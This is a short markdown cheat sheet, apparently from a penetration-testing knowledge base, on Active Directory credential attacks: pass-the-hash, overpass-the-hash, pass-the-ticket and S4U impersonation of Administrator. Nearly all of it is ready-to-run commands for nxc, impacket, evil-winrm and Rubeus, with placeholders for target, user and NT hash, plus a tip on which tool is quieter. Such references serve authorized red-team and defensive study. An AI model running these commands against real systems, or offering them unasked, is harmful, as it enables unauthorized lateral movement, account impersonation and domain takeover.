---
title: Pass-the-hash and pass-the-ticket
description: "Authenticate with NT hashes and Kerberos tickets: pass-the-hash, overpass-the-hash, pass-the-ticket, and S4U."
status: unverified
origin: privilege-escalation/active-directory-privesc.md §7, §19
related:
  - active-directory/credential-access
  - post-exploitation/lateral-movement
sources:
  - impacket
---

## Pass-the-Hash / Pass-the-Ticket / OverPass-the-Hash

```bash
# PtH — authenticate with NT hash, no plaintext
nxc smb TARGET_IP -u USER -H NTHASH
impacket-psexec  DOMAIN/USER@TARGET_IP -hashes :NTHASH
impacket-wmiexec DOMAIN/USER@TARGET_IP -hashes :NTHASH      # quieter than psexec
evil-winrm -i TARGET_IP -u USER -H NTHASH

# OverPass-the-Hash → get a TGT from the hash
impacket-getTGT DOMAIN/USER -hashes :NTHASH
export KRB5CCNAME=USER.ccache
impacket-psexec -k -no-pass DOMAIN/USER@TARGET.DOMAIN

# Rubeus (Windows)
PS> .\Rubeus.exe asktgt /user:USER /rc4:NTHASH /ptt
PS> .\Rubeus.exe ptt /ticket:ticket.kirbi
```

## Pass-the-ticket / S4U quick reference

```bash
export KRB5CCNAME=ticket.ccache
klist                                   # inspect
impacket-getST -spn cifs/HOST.DOMAIN -impersonate Administrator DOMAIN/SVC -hashes :NTHASH  # S4U
# Rubeus (Windows)
.\Rubeus.exe asktgt /user:USER /aes256:KEY /nowrap
.\Rubeus.exe s4u /ticket:TGT /impersonateuser:Administrator /msdsspn:cifs/HOST /ptt
```
